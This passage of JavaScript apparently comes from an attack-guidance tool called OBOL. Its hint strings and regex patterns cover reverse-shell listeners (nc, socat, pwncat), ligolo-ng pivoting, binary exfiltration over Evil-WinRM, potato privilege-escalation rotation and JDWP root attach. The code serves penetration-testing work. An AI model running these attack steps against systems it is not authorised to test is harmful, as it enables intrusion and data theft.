    if ((cmdObj && cmdObj.tool === 'ligolo-ng') || (action && (action.id === 'pivot-ligolo' || action.id === 'ligolo-tunnel-pivot') && /^session\b/i.test(s))) {
      return 'Run session, choose 1, and run start inside Kali Terminal 1 (ligolo-ng >> prompt), then paste "Starting tunnel to ..." (or click the Next Step button above) to advance to the final route step.';
    }
    if (/\bip\s+route\s+(?:add|replace)\b[^\n]*\bdev\s+ligolo\b/i.test(s)) {
      return 'Run this command in a normal (kali@kali) bash terminal (Terminal 2, NOT inside ligolo-ng >>) and paste the ip route output back.';
    }
    if (/\bsshuttle\b|\bssh\s+-(?:[fNT]+\s+)*[DLR]\s/i.test(s)) {
      return 'Paste the "Connected to server" line (or a quick curl / proxychains check through the tunnel).';
    }
    if (/\b(?:rlwrap\s+)?nc(?:\.traditional)?\s+-[a-z]*l[a-z]*p?\b|\bsocat\s+TCP-LISTEN\b|\bpwncat(?:-cs)?\b/i.test(s)) {
      return 'Leave this listener running in Terminal 1; once your shell catches, run id or whoami and paste that back.';
    }
    if (action && extractCallbackListenerPort(action, cmdObj, s, dirs, OBOL.store && OBOL.store.active && OBOL.store.active())) {
      return 'Switch to your listener terminal (not this window) - once the shell connects, run whoami (or id) and paste the listener connection + output back.';
    }
    if (action && action.id === 'windows-custom-binary-triage') {
      if (/\b(?:ThreadingHTTPServer|impacket-smbserver)\b/i.test(s)) {
        return 'Leave this receiver running in Kali Terminal 1, paste the startup or "[+] Saved /tmp/triage/..." line back, and click Next -> Step 2 (or Step 3 once saved).';
      }
      if (/\bInvoke-WebRequest\b[^\r\n]*-Method\s+Post\b/i.test(s)) {
        return 'Run inside your Evil-WinRM / target PowerShell prompt to upload the binary to Kali, paste the output (even blank HTTP 200) back, and click Next -> Step 3.';
      }
      if (/^\s*download\s+/i.test(s)) {
        return 'Run inside your active Evil-WinRM prompt, paste the "Info: Download successful" line back, and click Next -> Step 2 to inspect /tmp/triage/.';
      }
      if (/\bCopy-Item\b[^\r\n]*\\\\/i.test(s)) {
        return 'Run inside your target PowerShell prompt to copy the binary over SMB, then click Next -> Step 3 to inspect /tmp/triage/.';
      }
      if (/\b(?:ilspycmd|monodis|strings)\b/i.test(s)) {
        return 'Paste the file type, .NET IL, or filtered strings output back; OBOL extracts embedded credentials, hashes, Process.Start PATH hijacks, or [DllImport] targets automatically.';
      }
      if (/GetEncoding\s*\(\s*28591\s*\)|Win32_Service/i.test(s)) {
        return 'Paste the ACL, Win32_Service binding, PE type, and clean printable-strings block here; OBOL detects whether the binary can be hijacked or holds embedded credentials.';
      }
      if (/Start-Job\b[^\r\n]*Wait-Job/i.test(s)) {
        return 'Paste the CLI usage or assertion panic output (including any MD5/SHA hashes in left/right diffs) back so OBOL queues cracking or flags.';
      }
    }
    if ((/\bpython3?\s+-m\s+http\.server\b|\bupdog\b|\bimpacket-smbserver\b/i.test(s)) && !/\bpython3?\s+-m\s+http\.server\b[^\n;&)]*&\s*\)/i.test(s)) {
      return 'Leave this file server running in Terminal 1 while the target fetches the staged file, then paste the transfer log or target output.';
    }
    return '';
  }

  function _scopedFactValues(facts, kind, targetIp) {
    if (!facts) return [];
    var scope = targetIp ? ('host:' + targetIp) : '';
    if (Array.isArray(facts.facts)) {
      var out = [];
      for (var i = 0; i < facts.facts.length; i++) {
        var f = facts.facts[i];
        if (!f || f.state !== 'supported' || f.kind !== kind) continue;
        if (scope && f.scope && f.scope !== scope && f.scope !== 'host:target') continue;
        if (f.value && typeof f.value === 'object') out.push(f.value);
      }
      return out;
    }
    if (typeof facts.values === 'function') return facts.values(kind) || [];
    return [];
  }

  function renderWebSurfaceStrip(action, facts, eng, targetIp) {
    if (!action) return '';
    var BC = OBOL.burpCopilot || null;
    var eligibleBurp = !!(BC && BC.isEligibleMove(action));
    var phase = (OBOL.phases && OBOL.phases.phaseOfAction) ? OBOL.phases.phaseOfAction(action) : '';
    var isWebOriginMove = (phase === 'web' || action.id === 'recon-web-triage' || action.id === 'content-discovery' || action.id === 'ftp-webroot-upload-webshell');
    if (!eligibleBurp && !isWebOriginMove) return '';

    var ui = (eng && eng.ui) || {};
    var tKey = String(targetIp || (eng && eng.params && eng.params.target) || '').trim();
    var woInfo = (isWebOriginMove && OBOL.command && typeof OBOL.command.webOrigins === 'function')
      ? OBOL.command.webOrigins(facts, { target: tKey, engagement: eng })
      : null;
    var multiWebOrigins = (woInfo && Array.isArray(woInfo.all) && woInfo.all.length >= 2) ? woInfo.all : [];

    var formFacts = _scopedFactValues(facts, 'web.forms_discovered', targetIp);
    var forms = [];
    var seenForms = {};
    var links = [];
    var seenLinks = {};
    formFacts.forEach(function (fv) {
      (fv.forms || []).forEach(function (fm) {
        var k = (fm.method || 'GET') + ' ' + (fm.action || '/');
        if (!seenForms[k]) { seenForms[k] = 1; forms.push(fm); }
      });
      (fv.links || []).forEach(function (lk) {
        var lkKey = lk.pathname || lk.href || '';
        if (lkKey && !seenLinks[lkKey]) { seenLinks[lkKey] = 1; links.push(lk); }
      });
    });

    if (!forms.length && !links.length && !eligibleBurp && !multiWebOrigins.length) return '';

    var selFormIdx = (tKey && ui.selectedFormByTarget && typeof ui.selectedFormByTarget[tKey] === 'number') ? ui.selectedFormByTarget[tKey] : 0;
    if (selFormIdx < 0 || selFormIdx >= forms.length) selFormIdx = 0;

    var html = '<div class="ns-web-strip">';
    if (multiWebOrigins.length >= 2) {
      var activeOrigin = (woInfo.primary && woInfo.primary.origin) || multiWebOrigins[0].origin;
      html += '<div class="ns-web-strip-main" role="group" aria-label="Target web origin">'
        + '<span class="ns-web-strip-k">Web Origin (' + multiWebOrigins.length + ' ports):</span>'
        + '<div class="ns-form-picker">'
        + multiWebOrigins.map(function (woItem) {
            var on = woItem.origin === activeOrigin;
            return '<button type="button" class="ns-form-pill' + (on ? ' on' : '') + (woItem.mapped ? ' is-done' : '') + '" data-select-web-origin="' + U.attr(woItem.origin) + '" data-target-ip="' + U.attr(tKey) + '" aria-pressed="' + (on ? 'true' : 'false') + '">'
              + (woItem.mapped ? '\u2713 ' : '') + esc(woItem.origin) + '</button>';
          }).join('')
        + '</div></div>';
    }
    if (forms.length || links.length) {
      html += '<div class="ns-web-strip-main">'
        + '<span class="ns-web-strip-k">Discovered Forms &amp; Parameters:</span>';
      if (forms.length > 1) {
        html += '<div class="ns-form-picker" role="group" aria-label="Select discovered HTML form">'
          + forms.map(function (fm, idx) {
            var on = idx === selFormIdx;
            return '<button type="button" class="ns-form-pill' + (on ? ' on' : '') + '" data-select-form="' + idx + '" data-target-ip="' + U.attr(tKey) + '" aria-pressed="' + (on ? 'true' : 'false') + '">'
              + esc((fm.method || 'GET') + ' ' + (fm.action || '/')) + '</button>';
          }).join('')
          + '</div>';
      }
      if (forms.length) {
        var activeFm = forms[selFormIdx];
        var fChips = (activeFm.fields || []).slice(0, 6).map(function (fl) {
          return '<code class="ns-web-field-chip">' + esc(fl.name + (fl.type && fl.type !== 'text' ? (':' + fl.type) : '')) + '</code>';
        }).join(' ');
        html += '<span class="ns-web-form-summary"><code>' + esc((activeFm.method || 'GET') + ' ' + (activeFm.action || '/')) + '</code>'
          + (fChips ? (' ' + fChips) : '')
          + (activeFm.hasCsrf ? ' <span class="ns-csrf-badge">CSRF token auto-wired</span>' : '')
          + ((activeFm.isMultipart || activeFm.hasFile) ? ' <span class="ns-csrf-badge">Multipart upload</span>' : '')
          + '</span>';
      } else if (links.length) {
        var lChips = links.slice(0, 4).map(function (lk) {
          var pNames = (lk.params || []).map(function (p) { return p.name; }).join(',');
          return '<code class="ns-web-field-chip">' + esc('GET ' + (lk.pathname || '/') + (pNames ? ('?' + pNames) : '')) + '</code>';
        }).join(' ');
        html += '<span class="ns-web-form-summary">' + lChips + '</span>';
      }
      html += '</div>';
    }

    if (eligibleBurp) {
      var curMode = BC.shouldAutoOpen(action, facts, eng, tKey) ? 'burp' : 'cli';
      html += '<div class="ns-web-mode-toggle" role="group" aria-label="Web execution mode">'
        + '<button type="button" class="ns-web-mode-btn' + (curMode === 'cli' ? ' on' : '') + '" data-web-mode="cli" data-action="' + esc(action.id) + '" aria-pressed="' + (curMode === 'cli' ? 'true' : 'false') + '">1-Click CLI (curl)</button>'
        + '<button type="button" class="ns-web-mode-btn' + (curMode === 'burp' ? ' on' : '') + '" data-web-mode="burp" data-action="' + esc(action.id) + '" aria-pressed="' + (curMode === 'burp' ? 'true' : 'false') + '">Burp Guide</button>'
        + '</div>';
    }

    html += '</div>';
    return html;
  }

  function renderMultiListenerHint(action, facts, targetIp) {
    if (!action || (action.id !== 'pivot-reach-listener' && action.id !== 'jdwp-local-privesc')) return '';
    var listFacts = _scopedFactValues(facts, 'scan.local.listeners', targetIp)
      .concat(_scopedFactValues(facts, 'pivot.portforward_candidate', targetIp))
      .concat(_scopedFactValues(facts, 'host.listen_socket', targetIp));
    var seenPorts = {};
    listFacts.forEach(function (lv) {
      if (!lv) return;
      var rawP = lv.port || lv.local_port || lv.lport;
      if (rawP) {
        var sp = String(rawP).replace(/^.*:/, '').trim();
        if (/^\d{1,5}$/.test(sp)) seenPorts[sp] = 1;
      }
      if (Array.isArray(lv.ports)) {
        lv.ports.forEach(function (pe) {
          var pVal = (pe && typeof pe === 'object') ? (pe.port || pe.local_port || pe.lport) : pe;
          var pStr = String(pVal == null ? '' : pVal).replace(/^.*:/, '').trim();
          if (/^\d{1,5}$/.test(pStr)) seenPorts[pStr] = 1;
        });
      }
    });
    var jdwpVals = _scopedFactValues(facts, 'vuln.jdwp', targetIp);
    jdwpVals.forEach(function (jv) {
      if (jv && (jv.port || jv.jdwp_port)) seenPorts[String(jv.port || jv.jdwp_port)] = 1;
    });
    var portList = Object.keys(seenPorts);
    var jdwpPorts = portList.filter(function (p) { return /^(?:8000|5005|8787)$/.test(p); });
    var secondaryPorts = portList.filter(function (p) { return !/^(?:22|80|135|139|443|445|3389|5985|5986|8000|5005|8787)$/.test(p); });
    if (!(jdwpPorts.length > 0 && secondaryPorts.length > 0) && !(action.id === 'pivot-reach-listener' && portList.length >= 2)) {
      return '';
    }
    var jDesc = jdwpPorts.length ? jdwpPorts.join(', ') : '8000 / 5005 / 8787';
    var secDesc = secondaryPorts.length ? secondaryPorts.join(', ') : '5000';
    return '<div class="ns-console-callout ns-multi-listener-hint" role="note" aria-label="Multi-listener priority hint" style="margin-bottom:8px">'
      + '<div class="ns-console-callout-head">'
      + '<span class="ns-console-callout-badge">MULTI-LISTENER HINT</span>'
      + '<span class="ns-console-callout-title">Prioritize Java JDWP debug socket (<code>:' + esc(jDesc) + '</code>) for direct root JVM attach before secondary local HTTP/app listeners (<code>:' + esc(secDesc) + '</code>).</span>'
      + '</div></div>';
  }

  // The default command for a move at a locus: the house-toolkit (nxc) pick, a switchless probe first, never
  // a command already settled by a held fact, never one still gated on an unearned fact, and preferring
  // untried commands over those already run in the current access epoch.
  function isGuidedStepperMove(move) {
    if (!move) return false;
    if (OBOL.pack && typeof OBOL.pack.isGuidedSequenceMove === 'function') {
      return OBOL.pack.isGuidedSequenceMove(move);
    }
    return !!(move.stepper || (move.sequence && (move.id === 'pivot-ligolo' || move.id === 'ligolo-tunnel-pivot' || move.id === 'pivot-chisel-socks' || move.id === 'dns-tunnel')));
  }

  function isStepperForLocus(move, locus) {
    if (isGuidedStepperMove(move)) return true;
    return !!(move && move.onhost_stepper && locus === 'onhost');
  }

  function sortSeqByOrder(move, list, getIdx) {
    var cmds = (move && Array.isArray(move.commands)) ? move.commands : [];
    var hasOrder = false;
    for (var i = 0; i < list.length; i++) {
      var c = cmds[getIdx(list[i])];
      if (c && typeof c.seq_order === 'number') { hasOrder = true; break; }
    }
    if (!hasOrder) return list;
    return list.slice().sort(function (a, b) {
      var ia = getIdx(a), ib = getIdx(b);
      var ca = cmds[ia], cb = cmds[ib];
      var oa = (ca && typeof ca.seq_order === 'number') ? ca.seq_order : ia;
      var ob = (cb && typeof cb.seq_order === 'number') ? cb.seq_order : ib;
      return oa !== ob ? (oa - ob) : (ia - ib);
    });
  }

  function clearForeignMethodStepPins(eng, targetIp) {
    var map = eng && eng.ui && eng.ui.methodStepByAction;
    if (!map) return;
    Object.keys(map).forEach(function (actK) {
      var recK = map[actK];
      if (!recK || !recK.target || (targetIp && recK.target !== targetIp)) {
        delete map[actK];
      }
    });
  }

  function getPinnedMethodStep(eng, actionId, targetIp) {
    var map = eng && eng.ui && eng.ui.methodStepByAction;
    var rec = map && actionId ? map[actionId] : null;
    if (!rec || typeof rec.idx !== 'number' || rec.idx < 0) return -1;
    if (rec.batchSelected) return -1;
    if (rec.target && targetIp && rec.target !== targetIp) return -1;
    if (actionId === 'validate-credential' && !rec.target) return -1;
    var curLen = (eng && Array.isArray(eng.activities)) ? eng.activities.length : 0;
    return rec.actLen === curLen ? rec.idx : -1;
  }

  function firstCmdIndexForLocus(move, locus, facts, variants) {
    if (!move) return 0;
    var isStepper = isStepperForLocus(move, locus);
    var keepGuidedSettled = isGuidedStepperMove(move);
    var eng = OBOL.store.active() || {};
    var commandParams = move.resolvedContext ? move.resolvedContext.params : Object.assign({}, eng.params || {}, facts && facts.context ? {target:facts.context.target} : {});
    var targetIp = move.contextTarget || (commandParams && commandParams.target) || '';
    var filled = variants || OBOL.command.fillAll(move, facts, fillOptsForTarget(eng, commandParams, targetIp, move));
    var curEpoch = (OBOL.pack && OBOL.pack.accessEpoch && facts) ? OBOL.pack.accessEpoch(facts) : '';
    function isUnusableLinuxSshStep(act, cmd, cf) {
      if (!act || act.id !== 'flag-hunt-linux' || !cmd || !cf || typeof cf.has !== 'function') return false;
      var t = (OBOL.pack && OBOL.pack.commandTool) ? OBOL.pack.commandTool(cmd) : String(cmd.tool || '').toLowerCase();
      if (t !== 'ssh' && !/\bssh\b/i.test(String(cmd.run || ''))) return false;
      return (cf.has('foothold.linux') || cf.has('access.shell'))
        && !cf.has('ssh.authenticated') && !cf.has('loot.ssh_key')
        && !cf.has('credential.ssh_key') && !cf.has('credential.available');
    }
    function isGatedCmd(cmd, i) {
      var commandFacts = facts && facts.forAction ? facts.forAction(move, cmd) : facts;
      return (move.eligible && commandFacts && !move.eligible(commandFacts))
        || (!keepGuidedSettled && OBOL.pack.commandSettled(cmd, commandFacts))
        || isUnusableLinuxSshStep(move, cmd, commandFacts)
        || (OBOL.pack.commandIsEligible && !OBOL.pack.commandIsEligible(cmd, commandFacts, move))
        || cmdGated(filled[i]);
    }
    function isTriedCmd(cmd, i) {
      var commandFacts = facts && facts.forAction ? facts.forAction(move, cmd) : facts;
      if (keepGuidedSettled && OBOL.pack && OBOL.pack.commandSettled && OBOL.pack.commandSettled(cmd, commandFacts)) {
        return true;
      }
      var ctx = (commandFacts && commandFacts._resolvedContext) || move.resolvedContext || (facts && facts._resolvedContext);
      var tgt = move.contextTarget || (ctx && ctx.target) || (commandParams && commandParams.target) || '';
      var v = filled[i] || {};
      var cmdStr = v.filled || v.run || '';
      if (isStepper && /^upload\s+.*\bagent\.exe\b/i.test(cmdStr) && OBOL.pack && OBOL.pack.isToolStagedOnHost && OBOL.pack.isToolStagedOnHost({ key: 'ligolo_agent_win', file: 'agent.exe' }, commandFacts, { factsOnly: true })) {
        return true;
      }
      if (isStepper && move && (move.id === 'pivot-ligolo' || move.id === 'ligolo-tunnel-pivot') && /\bagent(?:\.exe)?\b[^\n]*-connect\b/i.test(cmdStr)) {
        var agentJoinedAct = (eng.activities || []).some(function (a) {
          if (!a) return false;
          var aTgt = a.target || (/^host:/.test(a.scope || '') ? a.scope.slice(5) : '');
          if (tgt && aTgt && aTgt !== tgt) return false;
          return /\bAgent joined\b/i.test(String(a.output || a.stdout || ''));
        });
        if (agentJoinedAct) return true;
      }
      var checkFn = ((isStepper || (cmd && cmd.method_step >= 1)) && OBOL.command && OBOL.command.commandRanExactOrSig)
        ? OBOL.command.commandRanExactOrSig
        : (OBOL.command && OBOL.command.commandWasRun);
      var wasRun = checkFn
        ? checkFn(cmdStr, eng.activities || [], commandParams, tgt, curEpoch)
        : false;
      return wasRun || cmdWasTriedInEpoch(move, cmd, v, eng, curEpoch, tgt, ctx);
    }
    if (isStepper && Array.isArray(move.commands) && move.commands.length) {
      var seqMap = (eng.ui && eng.ui.seqStepByAction) || {};
      var validSeq = [];
      var restrictToLocus = !!(move.onhost_stepper && !isGuidedStepperMove(move) && locus);
      var targetMethodFilter = '';
      if (isGuidedStepperMove(move) && !restrictToLocus && OBOL.pack && typeof OBOL.pack.preferredCommandIndex === 'function'
          && move.commands.every(function (mc) { return !!(mc && mc.method); })) {
        var methSeen = {};
        for (var mi = 0; mi < move.commands.length; mi++) methSeen[move.commands[mi].method] = 1;
        if (Object.keys(methSeen).length > 1) {
          var prefMethIdx = OBOL.pack.preferredCommandIndex(move, locus || 'remote', facts || null, isGatedCmd, isTriedCmd);
          if (move.commands[prefMethIdx] && move.commands[prefMethIdx].method) {
            targetMethodFilter = String(move.commands[prefMethIdx].method);
          }
        }
      }
      for (var si = 0; si < move.commands.length; si++) {
        var sc = move.commands[si];
        if (!sc || sc.alt || isGatedCmd(sc, si)) continue;
        if (targetMethodFilter && String(sc.method || '') !== targetMethodFilter) continue;
        if (restrictToLocus && OBOL.pack.commandLocus(sc) !== locus) continue;
        validSeq.push(si);
      }
      if (!validSeq.length) {
        for (var sj = 0; sj < move.commands.length; sj++) {
          var scj = move.commands[sj];
          if (!scj || isGatedCmd(scj, sj)) continue;
          if (targetMethodFilter && String(scj.method || '') !== targetMethodFilter) continue;
          if (restrictToLocus && OBOL.pack.commandLocus(scj) !== locus) continue;
          validSeq.push(sj);
        }
      }
      validSeq = sortSeqByOrder(move, validSeq, function (x) { return x; });
      var pinnedIdx = typeof seqMap[move.id] === 'number' ? seqMap[move.id] : -1;
      var pPos = validSeq.indexOf(pinnedIdx);
      if (pPos >= 0) {
        var step1TriedOrAdvanced = isTriedCmd(move.commands[validSeq[0]], validSeq[0])
          || !!(nsSel.seqAdvancedInSession && nsSel.seqAdvancedInSession[move.id]);
        if (pPos === 0 || step1TriedOrAdvanced) {
          var isManualReview = (nsSel.id === move.id && nsSel.userCmd && nsSel.manualReviewStep === pinnedIdx);
          if (!isManualReview && isTriedCmd(move.commands[pinnedIdx], pinnedIdx)) {
            for (var sp = pPos + 1; sp < validSeq.length; sp++) {
              if (!isTriedCmd(move.commands[validSeq[sp]], validSeq[sp])) return validSeq[sp];
            }
            return validSeq[Math.min(pPos + 1, validSeq.length - 1)];
          }
          return pinnedIdx;
        }
      }
      for (var sk = 0; sk < validSeq.length; sk++) {
        var idxCand = validSeq[sk];
        if (!isTriedCmd(move.commands[idxCand], idxCand)) return idxCand;
      }
      return validSeq.length ? validSeq[0] : 0;
    }
    var cmds = Array.isArray(move.commands) ? move.commands : [];
    var pinnedGoalMap = eng && eng.ui && eng.ui.methodKeyByAction;
    var pinnedGoalRec = pinnedGoalMap && move.id ? pinnedGoalMap[move.id] : null;
    var pinnedGoalMethod = (pinnedGoalRec && pinnedGoalRec.method && (!pinnedGoalRec.target || !targetIp || pinnedGoalRec.target === targetIp))
      ? String(pinnedGoalRec.method)
      : '';
    if (move.id === 'vestacp-auth-rce' && pinnedGoalMethod === 'classic-curl' && facts && typeof facts.values === 'function') {
      var vpProfsPin = facts.values('web.panel_profile') || [];
      var hasV1Pin = vpProfsPin.some(function (vp) { return vp && /^(?:v1_form|v1_json)$/i.test(String(vp.mode || vp.api_style || '')); });
      var hasClPin = vpProfsPin.some(function (vp) { return vp && /^classic$/i.test(String(vp.mode || vp.api_style || '')); });
      if (hasV1Pin && !hasClPin) pinnedGoalMethod = '';
    }
    var hasPinnedGoalOption = false;
    if (pinnedGoalMethod) {
      for (var pgi = 0; pgi < cmds.length; pgi++) {
        var pgc = cmds[pgi];
        if (!pgc || pgc.method !== pinnedGoalMethod || isGatedCmd(pgc, pgi)) continue;
        if (locus && OBOL.pack.commandLocus(pgc) !== locus) continue;
        if (!isTriedCmd(pgc, pgi)) { hasPinnedGoalOption = true; break; }
      }
    }
    var baseIdx = hasPinnedGoalOption
      ? OBOL.pack.preferredCommandIndex(
          move,
          locus,
          facts || null,
          function (c, idx) { return isGatedCmd(c, idx) || !c || c.method !== pinnedGoalMethod; },
          isTriedCmd
        )
      : OBOL.pack.preferredCommandIndex(
          move,
          locus,
          facts || null,
          isGatedCmd,
          isTriedCmd
        );
    var baseCmd = cmds[baseIdx];
    if (baseCmd && facts && typeof facts.has === 'function' && facts.has('blocker.missing_tool') && !(OBOL.pack && OBOL.pack.isFlagHuntAction && OBOL.pack.isFlagHuntAction(move))) {
      var mtVals = (typeof facts.values === 'function') ? (facts.values('blocker.missing_tool') || []) : [];
      var mtNames = mtVals.map(function (v) { return String((v && (v.tool || v.missing_tool)) || '').trim().toLowerCase(); }).filter(Boolean);
      var cmdUsesMissingTool = function (cObj) {
        if (!cObj || !mtNames.length) return false;
        var ct = String(cObj.tool || '').toLowerCase();
        var cr = String(cObj.run || '').toLowerCase();
        return mtNames.some(function (mn) {
          return ct === mn || cr.indexOf(mn + ' ') >= 0 || cr.indexOf(' ' + mn + ' ') >= 0;
        });
      };
      var brokenMtMethods = {};
      for (var mbi = 0; mbi < cmds.length; mbi++) {
        var mbc = cmds[mbi];
        if (mbc && cmdUsesMissingTool(mbc)) {
          brokenMtMethods[String(mbc.method || ('idx:' + mbi))] = 1;
        }
      }
      if (cmdUsesMissingTool(baseCmd) || brokenMtMethods[String(baseCmd.method || ('idx:' + baseIdx))]) {
        var fbMt = -1;
        for (var mti = 0; mti < cmds.length; mti++) {
          var mtc = cmds[mti];
          if (!mtc || isGatedCmd(mtc, mti)) continue;
          if (locus && OBOL.pack.commandLocus(mtc) !== locus) continue;
          var mtm = String(mtc.method || ('idx:' + mti));
          if (!cmdUsesMissingTool(mtc) && !brokenMtMethods[mtm]) {
            if (fbMt < 0) fbMt = mti;
            if (!isTriedCmd(mtc, mti)) return mti;
          }
        }
        if (fbMt >= 0) return fbMt;
      }
    }
    if (baseCmd && move && move.id === 'seimpersonate' && facts && typeof facts.has === 'function') {
      var potatoFamOf = (OBOL.pack && OBOL.pack.potatoFamilyOf)
        ? OBOL.pack.potatoFamilyOf
        : function (s) {
            var mPot = /(PrintSpoofer|GodPotato|JuicyPotato|SigmaPotato|SweetPotato|RoguePotato)/i.exec(String(s || ''));
            return mPot ? mPot[1].toLowerCase() : '';
          };
      var engPot = (OBOL.store && OBOL.store.active) ? OBOL.store.active() : null;
      var potTgt = (OBOL.store && OBOL.store.activeTarget) ? OBOL.store.activeTarget() : '';
      var potFailInfo = (OBOL.pack && OBOL.pack.analyzePotatoFailures)
        ? OBOL.pack.analyzePotatoFailures(engPot, potTgt, facts)
        : { failedFams: {}, hasUnverifiedCb: false };
      var failedPotatoFams = potFailInfo.failedFams;
      var hasUnverifiedPotatoCb = potFailInfo.hasUnverifiedCb;
      if (hasUnverifiedPotatoCb) {
        var laNonFailed = -1, laAny = -1;
        for (var lai = 0; lai < cmds.length; lai++) {
          var lac = cmds[lai];
          if (!lac || lac.method !== 'local-admin' || isGatedCmd(lac, lai)) continue;
          if (locus && OBOL.pack.commandLocus(lac) !== locus) continue;
          if (laAny < 0) laAny = lai;
          var laFam = potatoFamOf(lac.run || lac.step_label || '');
          if (laFam && !failedPotatoFams[laFam] && !isTriedCmd(lac, lai)) {
            laNonFailed = lai;
            break;
          }
        }
        if (laNonFailed >= 0) return laNonFailed;
        if (laAny >= 0 && !isTriedCmd(cmds[laAny], laAny)) return laAny;
      }
      if (facts.has('blocker.potato')) {
        var basePotFam = potatoFamOf(baseCmd.run || baseCmd.step_label || '');
        if (basePotFam && (failedPotatoFams[basePotFam] || isTriedCmd(baseCmd, baseIdx))) {
          var potMethod = baseCmd.method || '';
          var rotIdx = OBOL.pack.preferredCommandIndex(
            move,
            locus,
            facts || null,
            function (pc, pi) {
              if (!pc || isGatedCmd(pc, pi)) return true;
              if (potMethod && pc.method && pc.method !== potMethod) return true;
              var pf2 = potatoFamOf(pc.run || pc.step_label || '');
              return !!(pf2 && failedPotatoFams[pf2]);
            },
            isTriedCmd
          );
          var rotCmd = cmds[rotIdx];
          var rotFam = rotCmd ? potatoFamOf(rotCmd.run || rotCmd.step_label || '') : '';
          if (rotCmd && (!potMethod || !rotCmd.method || rotCmd.method === potMethod) && (!rotFam || !failedPotatoFams[rotFam])) {
            return rotIdx;
          }
        }
      }
    }
    if (baseCmd && facts && typeof facts.has === 'function' && facts.has('blocker.missing_arsenal_file') && !(OBOL.pack && OBOL.pack.isFlagHuntAction && OBOL.pack.isFlagHuntAction(move))) {
      var baseIsLoadout = baseCmd.method === 'loadout' || /(?:\/\.obol\/arsenal|\bopt\/obol-arsenal|\bobol-py312\b)/i.test(String(baseCmd.run || ''));
      if (baseIsLoadout) {
        var fbAny = -1;
        for (var bi = 0; bi < cmds.length; bi++) {
          var bc = cmds[bi];
          if (!bc || isGatedCmd(bc, bi)) continue;
          if (locus && OBOL.pack.commandLocus(bc) !== locus) continue;
          if (bc.method && bc.method !== 'loadout') {
            if (fbAny < 0) fbAny = bi;
            if (!isTriedCmd(bc, bi)) return bi;
          }
        }
        if (fbAny >= 0) return fbAny;
      }
    }
    var _inBandPreferredNow = !!(baseCmd && baseCmd.method === "inband" && OBOL.ports && typeof OBOL.ports.shouldPreferInBand === "function" && OBOL.ports.shouldPreferInBand(OBOL.store && OBOL.store.active ? OBOL.store.active() : null, facts, (OBOL.store && OBOL.store.activeTarget && OBOL.store.activeTarget()) || ""));
    var _isLoadoutTierMethod = !!(baseCmd && (baseCmd.method === 'loadout' || baseCmd.method === 'self_contained' || baseCmd.method === 'ondemand'));
    if (!_inBandPreferredNow && _isLoadoutTierMethod && !(OBOL.pack && OBOL.pack.isFlagHuntAction && OBOL.pack.isFlagHuntAction(move))) {
      var prof = arsenalProfile();
      if (prof && prof.tools) {
        var methodGroups = [], methodByKey = {};
        for (var mi = 0; mi < cmds.length; mi++) {
          var mc = cmds[mi];
          if (!mc || isGatedCmd(mc, mi)) continue;
          if (locus && OBOL.pack.commandLocus(mc) !== locus) continue;
          if (!(mc.method || mc.method_label)) continue;
          var mKey = mc.method ? ('m:' + mc.method) : ('cmd:' + mi);
          if (!methodByKey[mKey]) {
            methodByKey[mKey] = { key: mKey, indices: [], vetted: null };
            methodGroups.push(methodByKey[mKey]);
          }
          methodByKey[mKey].indices.push(mi);
          if (!methodByKey[mKey].vetted) {
            var ve = vettedLoadoutCliForCmd(mc, prof);
            if (ve) methodByKey[mKey].vetted = ve;
          }
        }
        var baseVetted = vettedLoadoutCliForCmd(baseCmd, prof);
        if (methodGroups.length > 1 && !(baseVetted && !isTriedCmd(baseCmd, baseIdx))) {
          for (var mg = 0; mg < methodGroups.length; mg++) {
            var grp = methodGroups[mg];
            if (!grp.vetted) continue;
            for (var gi = 0; gi < grp.indices.length; gi++) {
              var candIdx = grp.indices[gi];
              if (!isTriedCmd(cmds[candIdx], candIdx)) return candIdx;
            }
          }
        }
      }
    }
    return baseIdx;
  }
  // "Because <held gate> → expect <first payoff>" - the attack-graph cause/effect in one plain line.
  function _isPartialLinuxEnumForTarget(eng, tgtIp) {
    if (!eng || !Array.isArray(eng.activities)) return false;
    var acts = eng.activities.filter(function (la) {
      if (!la || (la.action_id || la.actionId) !== 'linux-enum') return false;
      var laT = la.target || (/^host:/.test(la.scope || '') ? la.scope.slice(5) : '');
      return !tgtIp || !laT || laT === tgtIp;
    });
    var last = acts.length ? acts[acts.length - 1] : null;
    if (acts.length >= 2 && Number(acts[0].at || 0) >= Number(acts[acts.length - 1].at || 0)) last = acts[0];
    return !!(last && last.outcome && last.outcome.kind === 'partial' && !last.outcome.retireCommand);
  }

  function nsNarrative(a, facts) {
    var because = '', gates = (a.requires_all || []).concat(a.requires_any || []);
    for (var i = 0; i < gates.length; i++) {
      var g = gates[i];
      if (facts.has(g) && !NS_INFRA[g] && g.indexOf('port:') !== 0) { because = OBOL.pack.chipLabel(g); break; }
    }
    var expectFact = (a.produces && a.produces.length) ? a.produces[0] : '';
    if (a.produces && a.produces.length > 1 && facts && typeof facts.has === 'function') {
      var hasWinOsNar = facts.has('os.windows') || facts.has('foothold.windows') || facts.has('winrm.reachable') || facts.has('smb.reachable');
      var hasLinOsNar = facts.has('os.linux') || facts.has('foothold.linux');
      if (hasWinOsNar && !hasLinOsNar && a.produces.indexOf('foothold.windows') >= 0) expectFact = 'foothold.windows';
      else if (hasLinOsNar && !hasWinOsNar && a.produces.indexOf('foothold.linux') >= 0) expectFact = 'foothold.linux';
    }
    var expect = expectFact ? OBOL.pack.chipLabel(expectFact) : '';
    var out = '';
    if (because) out += 'Because <span class="ns-k">' + esc(because) + '</span>';
    if (expect) out += (out ? ' <span class="ns-arrow">→</span> ' : '') + 'expect <span class="ns-k">' + esc(expect) + '</span>';
    return out || esc(U.firstSentence(a.hypothesis || ''));
  }

  // The command rows inside an expanded card: flush-left commands (no tool badge), each selectable and
  // tagged with its own locus + original index so the canvas and the toggle can address it. Reuses the
  // token-fill / "Needs:" / missing-tool logic from commandsBlock.
  function nsCommandRows(action, filled, selLocus, selIdx, spansBoth, facts, focusMode, cardTargetIp, massSweep) {
    var eng = OBOL.store.active() || {}, acts = eng.activities || [], params = eng.params || {};
    var gatedNeeds = {};   // earned-token -> 1, union across all hidden (gated) commands, for the affordance
    var unavailableVariants = {};
    var items = [];
    var seenCmdKeys = {};
    function _cmdDedupKey(loc, s) {
      return loc + '|' + String(s || '').trim()
        .replace(/'([A-Za-z0-9_@%+=:,./?!-]+)'/g, '$1')
        .replace(/"([A-Za-z0-9_@%+=:,./?!-]+)"/g, '$1')
        .replace(/\s+(?:-d|--domain)\s+\S+/g, '')
        .replace(/\s+/g, ' ');
    }
